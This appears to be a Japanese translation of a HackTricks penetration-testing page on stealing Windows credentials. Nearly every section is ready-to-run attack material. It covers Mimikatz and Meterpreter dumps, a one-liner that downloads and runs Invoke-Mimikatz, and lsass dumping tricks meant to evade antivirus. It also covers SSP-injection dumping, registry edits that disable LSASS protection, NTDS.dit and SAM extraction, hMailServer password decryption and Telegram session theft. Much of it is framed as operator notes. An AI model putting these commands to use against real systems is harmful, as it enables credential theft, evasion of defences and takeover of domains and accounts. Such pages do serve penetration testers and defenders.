# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Windowsの認証情報を窃取する

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Mimikatzの認証情報

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Mimikatzでできるその他のことは** [**このページ**](credentials-mimikatz.md)でご覧ください。

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**認証情報を保護する方法についてはこちらをご覧ください。**](credentials-protections.md) **これらの保護機能により、Mimikatzによる一部の認証情報の抽出を防げる可能性があります。**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Meterpreterで認証情報を取得する

[**認証情報プラグイン**](https://github.com/carlospolop/MSF-Credentials) **を**使用して、被害者のシステム内で**パスワードやハッシュを検索**してください。これは私が作成したものです。

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>AVの回避

### Procdump + Mimikatz

[**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)の**Procdump**は**正規のMicrosoftツール**であるため、Defenderでは検出されません。\
このツールを使って**lsassプロセスをダンプ**し、**ダンプをダウンロード**して、ダンプから**ローカルで** **認証情報を抽出**できます。

[SharpDump](https://github.com/GhostPack/SharpDump)を使うこともできます。

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

このプロセスは[SprayKatz](https://github.com/aas-n/spraykatz)で自動的に実行されます：`./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**注**：一部の**AV**は、**procdump.exeでlsass.exeをダンプすること**を**悪意のあるもの**として**検出する**場合があります、これは、文字列 **「procdump.exe」と「lsass.exe」** を**検出している**ためです。そのため、lsass.exeの**PID**を**引数**として**渡す**ほうが、より**検出されにくく**なります。procdumpには**代わりに** **lsass.exeという名前**を渡します。

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>**comsvcs.dll**を使ってlsassをダンプする

`C:\Windows\System32`にある**comsvcs.dll**というDLLは、クラッシュ時に**プロセスのメモリをダンプする**役割を担います。このDLLには **`MiniDumpW`という** **関数**が含まれており、`rundll32.exe`を使って呼び出すように設計されています。\
最初の2つの引数は使用してもしなくても構いませんが、3つ目の引数は3つの要素に分かれています。ダンプ対象のプロセスIDが最初の要素、ダンプファイルの保存場所が2つ目の要素で、3つ目の要素には必ず**full**という語を指定します。ほかに選択肢はありません。\
この3つの要素が解析されると、DLLはダンプファイルを作成し、指定したプロセスのメモリをそのファイルに転送します。\
**comsvcs.dll**を使えばlsassプロセスをダンプできるため、procdumpをアップロードして実行する必要はありません。この方法の詳細については、[https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords)をご覧ください。<sup>[[9]](#references)</sup>

実行には次のコマンドを使用します。

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**このプロセスは次を使って自動化できます** [**lssasy**](https://github.com/Hackndo/lsassy)。

**序数による呼び出し：** `rundll32.exe`は、`MiniDump`と名前を指定する代わりに、`#+000024`として同じ`comsvcs.dll`のエクスポートを呼び出せます。報告された事例では、`tasklist`と`find`でLSASSのPIDを特定しました。これはコマンドラインを変えるものであり、LSASSをダンプするために必要なアクセス権を変えるものではありません。出力ファイルの拡張子は`.dmp`である必要はありません。<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**タスク マネージャーを使って lsass をダンプする**

1. タスク バーを右クリックし、タスク マネージャーをクリックします
2. 「詳細」をクリックします
3. 「プロセス」タブで「ローカル セキュリティ機関プロセス」を探します
4. 「ローカル セキュリティ機関プロセス」を右クリックし、「ダンプ ファイルの作成」をクリックします。

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>procdump を使って lsass をダンプする

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump)は Microsoft 署名済みのバイナリで、[sysinternals](https://docs.microsoft.com/en-us/sysinternals/)スイートの一部です。

既存のシステム全体のクラッシュダンプや、アクセス可能なユーザーフォルダーにある圧縮コピーには、オフライン分析用の認証情報が残っている場合があります。`MEMORY.DMP`や`MEMORY.7z`などのファイル名は確認候補にすぎません。出所とアクセス権を検証し、利用可能または最新の認証情報が含まれていると決めつけないでください。

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>VM スナップショットからのオフライン認証情報抽出

読み取り可能な VM バックアップには、実行中のゲストや LSASS にアクセスできなくても、保存済みの**ゲストメモリイメージ**が含まれていることがあります。VMware では、`.vmsn`スナップショットのメタデータと、存在する場合は対応する`.vmem`を特定します。いずれも`.vmdk`ディスクイメージと混同しないでください。`VMkatz`はスナップショットまたは VM ディレクトリを入力として解析し、ゲストメモリからハッシュやチケットなどの[Windows ログオンセッション認証情報](credentials-mimikatz.md)を復元できます。仮想ディスクから SAM/LSA のデータを調べることもできます。必要なのはバックアップファイルへのアクセスであり、稼働中の VM に対するデバッグ権限ではありません。<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

チェックポイントの例では、スタンドアロン VM のスナップショットから**ローカル** Administrator の NT ハッシュを復元しました。ドメインに対する認証が成功したのは、別途パスワードの再利用を確認した後に限られます。バックアップから得たローカルハッシュが、そのままドメイン認証情報になるわけではありません。メモリに制約のあるホストでは、VMkatz はページを段階的にスキャンして解放できますが、スナップショットをより大容量の分析用ホストにコピーするほうが望ましい場合もあります。<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>PPLBlade を使って lsass をダンプする

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade)は、メモリダンプを難読化し、ディスクに保存せずにリモートワークステーションへ転送できる保護プロセスダンプツールです。

**主な機能**:

1. PPL 保護のバイパス
2. Defender のシグネチャベースの検出メカニズムを回避するためのメモリダンプファイルの難読化
3. ダンプファイルをディスクに保存せず、RAWおよびSMBアップロード方式でアップロードする（ファイルレスダンプ）

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – MiniDumpWriteDumpを使わない、SSPベースのLSASSダンプ

Ink Dragonは、`MiniDumpWriteDump`を一切呼び出さない3段階のダンパー、**LalsDumper**を展開します。そのため、このAPIに対するEDRフックは作動しません。<sup>[[3]](#references)</sup>

1. **ステージ1ローダー（`lals.exe`）** – `fdp.dll`内で小文字の`d`32文字からなるプレースホルダーを探し、`rtu.txt`への絶対パスで上書きします。パッチ適用済みDLLを`nfdp.dll`として保存し、`AddSecurityPackageA("nfdp","fdp")`を呼び出します。これにより、**LSASS**は悪意のあるDLLを新しいセキュリティサポートプロバイダー（SSP）として読み込みます。
2. **LSASS内のステージ2** – LSASSが`nfdp.dll`を読み込むと、DLLは`rtu.txt`を読み取り、各バイトに`0x20`をXOR演算してから、デコード済みのデータをメモリにマッピングし、実行を引き継ぎます。
3. **ステージ3ダンパー** – マッピングされたペイロードは、ハッシュ化されたAPI名から解決した**直接システムコール**を使ってMiniDumpの処理を再実装します（`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`）。`Tom`という専用エクスポート関数が`%TEMP%\<pid>.ddt`を開き、圧縮したLSASSダンプをファイルに書き込み、ハンドルを閉じることで、後から情報を持ち出せるようにします。

オペレーター向けメモ：

* `lals.exe`、`fdp.dll`、`nfdp.dll`、`rtu.txt`は同じディレクトリに置いてください。ステージ1ではハードコードされたプレースホルダーを`rtu.txt`への絶対パスで書き換えるため、これらを別々にすると一連の処理が機能しません。
* 登録は`HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`に`nfdp`を追加して行われます。この値を自分で登録しておけば、起動のたびにLSASSにSSPを再読み込みさせることができます。
* `%TEMP%\*.ddt`ファイルは圧縮ダンプです。ローカルで解凍してから、Mimikatz/Volatilityに読み込ませて認証情報を抽出します。
* `lals.exe`を実行するには、`AddSecurityPackageA`を成功させるために管理者権限とSeTcb権限が必要です。呼び出しが戻ると、LSASSが不正なSSPを透過的に読み込み、ステージ2を実行します。
* DLLをディスクから削除しても、LSASSからはアンロードされません。レジストリエントリを削除してLSASSを再起動（再起動）するか、長期的な永続化のために残しておきます。

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>SAMハッシュをダンプする

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>LSAシークレットをダンプする

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>対象DCからNTDS.ditをダンプする

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>対象DCからNTDS.ditのパスワード履歴をダンプする

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>NTDS.ditの各アカウントについてpwdLastSet属性を表示する

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>SAMとSYSTEMの窃取

これらのファイルは _C:\windows\system32\config\SAM_ および _C:\windows\system32\config\SYSTEM。_ に**配置**されています。しかし、保護されているため、**通常の方法でコピーすることはできません**。

### <span class="translation-source-anchor" id="from-registry"></span>レジストリから

これらのファイルを盗む最も簡単な方法は、レジストリからコピーを取得することです。

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

そのファイルをKaliマシンに**ダウンロード**し、次の方法で**ハッシュを抽出**します。

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>ボリュームシャドウコピー

このサービスを使うと、保護されたファイルをコピーできます。管理者権限が必要です。

読み取り可能なネットワーク共有上の、すでに公開されているスナップショットを使う別の手順については、[SMBの以前のバージョン](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share)をご覧ください。

#### <span class="translation-source-anchor" id="using-vssadmin"></span>vssadminを使用する

vssadminバイナリはWindows Serverのバージョンでのみ利用できます

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

ただし、**PowerShell**から同じ操作を実行できます。これは**SAMファイルをコピーする方法**の例です（使用するハードドライブは「C:」で、C:\users\Publicに保存します）が、保護されたファイルならどれでもコピーできます。

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

書籍掲載のコード: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

最後に、[**PSスクリプトInvoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1)を使って、SAM、SYSTEM、ntds.ditのコピーを作成することもできます。

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Active Directoryの認証情報 - NTDS.dit**

**NTDS.dit**ファイルは**Active Directory**の中核として知られ、ユーザーオブジェクト、グループ、およびそのメンバーシップに関する重要なデータを保持しています。ドメインユーザーの**パスワードハッシュ**はこのファイルに保存されています。このファイルは**拡張可能ストレージエンジン（ESE）** データベースで、**_%SystemRoom%/NTDS/ntds.dit_** にあります。

このデータベースには、主に次の3つのテーブルがあります。

- **データテーブル**：ユーザーやグループなどのオブジェクトに関する詳細を保存します。
- **リンクテーブル**：グループメンバーシップなどの関係を記録します。
- **SDテーブル**：各オブジェクトの**セキュリティ記述子**を保持し、保存されたオブジェクトのセキュリティとアクセス制御を担います。

Christoffer Anderssonによるデータベース層の研究では、これらのテーブルとバージョンごとの動作がさらに詳しく記録されています。<sup>[[8]](#references)</sup>

Windowsはこのファイルとのやり取りに _Ntdsa.dll_ を使用し、これは _lsass.exe_ によって使用されます。その後、**一部**の**NTDS.dit**ファイルが **`lsass`の**メモリ内に存在する可能性があります（**キャッシュ**を使ったパフォーマンス向上により、最近アクセスされたデータが見つかる可能性があります）。

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>NTDS.dit内のハッシュを復号する

ハッシュは3回暗号化されています。

1. **パスワード暗号化キー（PEK）** を**BOOTKEY**と**RC4**を使って復号します。
2. **ハッシュ**を**PEK**と**RC4**を使って復号します。
3. **ハッシュ**を**DES**を使って復号します。

**PEK**はすべてのドメイン コントローラーで**同じ値**ですが、**NTDS.dit**内では、そのドメイン コントローラー固有の**暗号化** そのドメイン コントローラーの **SYSTEM** ハイブ由来の **BOOTKEY**。そのため、資格情報を抽出するには**NTDS.dit**と**SYSTEM**（`C:\Windows\System32\config\SYSTEM`）の両方が必要です。

別の[カーネル ハンドル テーブルのリダイレクト手法](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md)を使えば、VSSを使わずに、すでに開かれているNTDSファイル オブジェクトをコピーできますが、ドメイン コントローラー上で任意のカーネル読み書きプリミティブが必要です。<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Ntdsutilを使ったNTDS.ditのコピー

Windows Server 2008以降で利用できます。

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

[**ボリューム シャドウ コピー**](#stealing-sam-and-system)の手法を使って**ntds.dit**ファイルをコピーすることもできます。**SYSTEMファイル**のコピーも必要です（同様に、[**レジストリからダンプするか、ボリューム シャドウ コピーを使う**](#stealing-sam-and-system)方法があります）。

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**NTDS.ditからのハッシュの抽出**

**NTDS.dit**と**SYSTEM**のファイルを**入手**したら、_secretsdump.py_ などのツールを使って**ハッシュを抽出**できます。

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

有効なドメイン管理者ユーザーを使って、**自動的に抽出**することもできます。

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

**サイズの大きなNTDS.ditファイル**は、[gosecretsdump](https://github.com/c-sto/gosecretsdump)を使って抽出することをお勧めします。

最後に、**Metasploitモジュール** _post/windows/gather/credentials/domain_hashdump_、または**mimikatz**の`lsadump::lsa /inject`も使用できます。

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**NTDS.ditからドメイン オブジェクトを抽出してSQLiteデータベースに保存する**

[ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite)を使って、NTDSオブジェクトをSQLiteデータベースに抽出できます。シークレットだけでなく、NTDS.ditファイルを取得済みの場合にさらに情報を抽出できるよう、オブジェクト全体とその属性も抽出されます。

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

`SYSTEM`ハイブは必須ではありませんが、シークレット（NTおよびLMハッシュ、平文パスワードなどの追加資格情報、Kerberosキーや信頼キー、NTおよびLMパスワード履歴）の復号に使用できます。その他の情報とともに、ユーザーおよびコンピューターのアカウントとそのハッシュ、UACフラグ、最終ログオン時刻とパスワード変更時刻、アカウントの説明、名前、UPN、SPN、グループと再帰的なメンバーシップ、組織単位の階層とメンバーシップ、信頼の種類、方向、属性を含む信頼されたドメインなどが抽出されます...

## Lazagne

バイナリは[こちら](https://github.com/AlessandroZ/LaZagne/releases)からダウンロードしてください。このバイナリを使って、さまざまなソフトウェアから資格情報を抽出できます。

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>SAMおよびLSASSから資格情報を抽出するその他のツール

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Windows Credentials Editor（WCE）

このツールを使うと、メモリから認証情報を抽出できます。ダウンロード先：[http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

SAMファイルから認証情報を抽出する

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

SAMファイルから認証情報を抽出する

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7)からダウンロードし、**実行する**だけでパスワードが抽出されます。

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>アイドル状態のRDPセッションの調査とセキュリティ制御の弱体化

Ink DragonのFinalDraft RATには、`DumpRDPHistory`タスカーが含まれており、その手法はあらゆるレッドチーム担当者に役立ちます。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>DumpRDPHistory形式のテレメトリ収集

* **外向きRDPの接続先** – `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`にあるすべてのユーザーハイブを解析します。各サブキーにはサーバー名、`UsernameHint`、最終書き込み時刻が格納されています。PowerShellを使ってFinalDraftのロジックを再現できます：

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **内向きRDPの証跡** – `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational`ログを照会し、イベントID **21**（ログオン成功）と**25**（切断）を調べて、誰がそのマシンを管理していたかを特定します：

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

どのドメイン管理者が定期的に接続しているかが分かったら、そのユーザーのセッションが**切断状態**でもまだ存在する間に、LalsDumperやMimikatzを使ってLSASSをダンプします。CredSSPとNTLMフォールバックにより、検証情報とトークンがLSASSに残るため、それらをSMB/WinRM経由で再利用して`NTDS.dit`を取得したり、ドメインコントローラー上に永続化を仕掛けたりできます。

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>FinalDraftが標的とするレジストリの設定変更

同じインプラントは、認証情報の窃取を容易にするため、いくつかのレジストリキーも改ざんします：<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1`は、受信RDPに対するRestricted Adminを無効にします。この設定は、ハッシュのパススルーを有効にするものでは**ありません**。値を`0`に設定すると、接続先でRestricted Adminが許可されますが、クライアントが`/RestrictedAdmin`を要求するか、Restricted Adminを必須とするポリシーを使用する必要があります。<sup>[[14]](#references)</sup>ハッシュだけではリモート管理者権限は得られません。[RDP認証の前提条件](../../network-services-pentesting/pentesting-rdp.md)を参照してください。<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1`はUACトークンのフィルタリングを無効にし、ローカル管理者がネットワーク経由で制限のないトークンを取得できるようにします。
* `DSRMAdminLogonBehavior=2`を設定すると、DCがオンラインの間にDSRM管理者がログオンできるようになり、攻撃者が利用できる組み込みの高権限アカウントがもう1つ増えます。
* `RunAsPPL=0`はLSASSのPPL保護を解除し、LalsDumperなどのダンプツールによるメモリアクセスを容易にします。

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>hMailServerの設定ファイルに保存された認証情報（侵害後）

インストール構成に応じて、該当する設定ファイル`C:\Program Files\hMailServer\Bin\hMailServer.ini`、`C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini`、`C:\ProgramData\hMailServer\hMailServer.ini`を確認します。読み取り可能で空でない`[Security] AdministratorPassword=`の値は、hMailServer管理者のパスワードハッシュです。WindowsのAdministratorパスワードを示すものではありません。その認証情報が復元された場合、Windowsアカウントへの横展開には、パスワードの再利用とログオン権限の両方を別途確認する必要があります。

SQL CEデータベースを使用するインストール環境では、INI内の別個の`[Database] Password=`値がデータベースを保護します。旧式のインストール環境では、この値は静的キー`THIS_KEY_IS_NOT_SECRET`と4バイト単位のワードのエンディアン入れ替えを用いてBlowfishで暗号化されています。INIから取得した16進文字列を、次のPythonスニペットで使用します。<sup>[[2]](#references)</sup>

まず、現在のアカウントでINIと対応するSQL CEデータベース`.sdf`の**両方**を読み取れることを確認してください。INIのパスワードはデータベースを保護するもので、データベース内に保存されたメールボックスアカウントのハッシュとは別物です。使用中のデータベースを調査またはアップグレードする場合は、必ず**コピー**を使用し、稼働中のファイルには手を加えないでください。

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

平文のパスワードを使い、ファイルロックを避けるためにSQL CEデータベースをコピーし、32ビットのプロバイダーを読み込んで、必要であればアップグレードしてからハッシュを照会します。

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

`accountpassword`列はhMailServerのハッシュ形式（hashcatモード`1421`）を使用します。解読されたメールボックスのパスワードをWindowsユーザーへの横展開に利用できるのは、そのパスワードがローカルまたはドメインのアカウントでも再利用されており、そのアカウントに必要なリモートログオン権限がある場合に限られます。

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>LSAログオンコールバックの傍受（LsaApLogonUserEx2）

一部のツールは、LSAログオンコールバック`LsaApLogonUserEx2`を傍受して**平文のログオンパスワード**を取得します。これは、認証パッケージのコールバックにフックを仕掛けるかラップし、認証情報を**ログオン中**（ハッシュ化される前）に取得して、ディスクに書き込むかオペレーターに返すという仕組みです。一般的には、LSAにインジェクトするか登録するヘルパーとして実装され、成功した対話型またはネットワークログオンのイベントごとに、ユーザー名、ドメイン、パスワードを記録します。<sup>[[1]](#references)</sup>

運用上の注意:
- 認証処理経路にヘルパーを読み込むには、ローカル管理者またはSYSTEMの権限が必要です。
- 取得した認証情報が現れるのは、ログオンが発生したときだけです（フックによって、対話型、RDP、サービス、またはネットワークログオンが対象になります）。

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>SSMSの保存済み接続情報（sqlstudio.bin）

SQL Server Management Studio（SSMS）は、ユーザーごとの`sqlstudio.bin`ファイルに保存済み接続情報を保管します。専用のダンプツールを使うと、このファイルを解析して保存済みのSQL認証情報を復元できます。コマンド出力しか返せないシェルでは、ファイルをBase64にエンコードし、標準出力に表示して持ち出すことがよくあります。<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

オペレーター側でファイルを再構築し、ダンプツールをローカルで実行して認証情報を復元します。

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Chrome DevTools Protocolを介したブラウザーのセッションおよびCookieの窃取

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Telegram Desktopの`tdata`セッション窃取

Telegram Desktopは、認証情報とアカウント状態を **`tdata`** ディレクトリに保存します。コピーしたセッションは、認証が有効な間、互換性のあるツールで読み込むことで、アカウントのパスワードなしに認証できます。ローカルデータの暗号化が有効な場合、窃取側はパスコードも必要です。認証済みセッションからは、本人確認情報、ダイアログやメンバーシップのメタデータ、メッセージ、ダウンロード可能なメディアにアクセスできます。<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>検出と取得

インストール版とポータブル版の両方の構成を検索します。Microsoft Store のパッケージ名にはばらつきがあるため、`TelegramMessenge`を含むパッケージディレクトリを列挙し、その`LocalCache\Roaming`サブツリーを調べます。<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

